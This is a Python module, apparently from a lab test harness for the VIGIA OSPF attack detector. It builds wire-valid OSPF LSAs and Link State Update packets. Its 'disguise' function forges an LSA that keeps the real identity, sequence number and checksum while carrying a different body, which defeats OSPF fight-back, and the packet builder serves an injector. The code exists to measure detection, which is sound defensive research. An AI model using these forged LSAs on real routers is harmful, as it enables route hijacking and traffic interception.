# SPDX-License-Identifier: Apache-2.0
"""Construct OSPF LSAs for the attack matrix — LAB USE ONLY.

Pure, dependency-free LSA byte construction (stdlib only), so it can be unit
tested and used to generate the stimuli/observation streams the detection
matrix measures against. Sending anything on a wire lives in ``inject.py``,
which is guarded and refuses to run outside the isolated lab.

These reproduce *published* IGP attacks (Nakibly et al., NDSS 2012) for the
sole purpose of measuring whether, how fast, and how reliably VIGIA detects
them. See ``../README.md`` and ``attacks/README.md``.
"""

from __future__ import annotations

import hashlib

# OSPF wire offsets (mirror sensor/include/ospf.h).
LSA_HDR_LEN = 20
OFF_AGE = 0
OFF_OPTIONS = 2
OFF_TYPE = 3
OFF_LSID = 4
OFF_ADVRTR = 8
OFF_SEQ = 12
OFF_CKSUM = 16
OFF_LENGTH = 18

MAX_AGE = 3600
MAX_SEQ = 0x7FFFFFFF
INITIAL_SEQ = -0x7FFFFFFF  # 0x80000001 as signed


def _u16(b: bytearray, off: int, v: int) -> None:
    b[off] = (v >> 8) & 0xFF
    b[off + 1] = v & 0xFF


def _u32(b: bytearray, off: int, v: int) -> None:
    v &= 0xFFFFFFFF
    b[off] = (v >> 24) & 0xFF
    b[off + 1] = (v >> 16) & 0xFF
    b[off + 2] = (v >> 8) & 0xFF
    b[off + 3] = v & 0xFF


def ls_checksum(lsa: bytes) -> int:
    """Fletcher LS checksum (RFC 1008/ISO 8473) to store, assuming the checksum
    field is zero. Matches ``fletcher_lsa_compute`` in the sensor."""
    n = len(lsa)
    c0 = c1 = 0
    for i in range(OFF_OPTIONS, n):
        c0 = (c0 + lsa[i]) % 255
        c1 = (c1 + c0) % 255
    span_len = n - OFF_OPTIONS
    cksum_off = OFF_CKSUM - OFF_OPTIONS  # 14
    x = ((span_len - cksum_off - 1) * c0 + (255 - (c1 % 255))) % 255
    if x == 0:
        x = 255
    y = 510 - c0 - x
    if y > 255:
        y -= 255
    return (x << 8) | (y & 0xFF)


def build_lsa(
    lsa_type: int,
    link_state_id: int,
    adv_router: int,
    seq: int,
    age: int = 10,
    body: bytes = b"\x00\x00\x00\x00",
    *,
    checksum: int | None = None,
) -> bytes:
    """Build a wire-valid LSA. If ``checksum`` is given it is written verbatim
    (used to forge a disguise); otherwise a correct Fletcher checksum is set."""
    total = LSA_HDR_LEN + len(body)
    b = bytearray(total)
    _u16(b, OFF_AGE, age)
    b[OFF_OPTIONS] = 0x22
    b[OFF_TYPE] = lsa_type
    _u32(b, OFF_LSID, link_state_id)
    _u32(b, OFF_ADVRTR, adv_router)
    _u32(b, OFF_SEQ, seq & 0xFFFFFFFF)
    _u16(b, OFF_LENGTH, total)
    b[LSA_HDR_LEN:] = body
    _u16(b, OFF_CKSUM, 0)
    _u16(b, OFF_CKSUM, checksum if checksum is not None else ls_checksum(bytes(b)))
    return bytes(b)


def disguise(real_lsa: bytes, new_body: bytes) -> bytes:
    """Craft a disguised LSA: same identity, same sequence, and the SAME stored
    checksum field as ``real_lsa``, but a different body — the condition that
    defeats OSPF fight-back. The sensor catches it via the body digest."""
    assert len(new_body) == len(real_lsa) - LSA_HDR_LEN, "body length must match"
    stored_cksum = (real_lsa[OFF_CKSUM] << 8) | real_lsa[OFF_CKSUM + 1]
    return build_lsa(
        lsa_type=real_lsa[OFF_TYPE],
        link_state_id=int.from_bytes(real_lsa[OFF_LSID : OFF_LSID + 4], "big"),
        adv_router=int.from_bytes(real_lsa[OFF_ADVRTR : OFF_ADVRTR + 4], "big"),
        seq=int.from_bytes(real_lsa[OFF_SEQ : OFF_SEQ + 4], "big", signed=True),
        age=int.from_bytes(real_lsa[OFF_AGE : OFF_AGE + 2], "big"),
        body=new_body,
        checksum=stored_cksum,
    )


def body_digest(lsa: bytes) -> str:
    """SHA-256 over the LSA minus the 2-byte age, hex — matches sensor+agent."""
    return hashlib.sha256(lsa[2:]).hexdigest()


# --- OSPF packet assembly (for the lab injector) -------------------------

OSPF_HDR_LEN = 24
H_OFF_CKSUM = 12
H_OFF_AUTH = 16
TYPE_LSUPD = 4


def _ones_complement(data: bytes, skip: range) -> int:
    s = 0
    for i in range(0, len(data) - 1, 2):
        if i in skip or (i + 1) in skip:
            continue
        s += (data[i] << 8) | data[i + 1]
    if len(data) & 1:
        last = len(data) - 1
        if last not in skip:
            s += data[last] << 8
    while s >> 16:
        s = (s & 0xFFFF) + (s >> 16)
    return (~s) & 0xFFFF


def build_ospf_lsu(router_id: int, area_id: int, lsas: list[bytes]) -> bytes:
    """Assemble an OSPFv2 Link State Update packet carrying ``lsas``. Fills the
    standard header checksum (auth field treated as zero, AuType null)."""
    body = bytearray(4)  # #LSAs
    _u32(body, 0, len(lsas))
    for lsa in lsas:
        body += lsa
    total = OSPF_HDR_LEN + len(body)
    pkt = bytearray(OSPF_HDR_LEN) + body
    pkt[0] = 2  # version
    pkt[1] = TYPE_LSUPD
    _u16(pkt, 2, total)
    _u32(pkt, 4, router_id)
    _u32(pkt, 8, area_id)
    _u16(pkt, H_OFF_CKSUM, 0)
    skip = range(H_OFF_AUTH, H_OFF_AUTH + 8)
    _u16(pkt, H_OFF_CKSUM, _ones_complement(bytes(pkt), skip))
    return bytes(pkt)
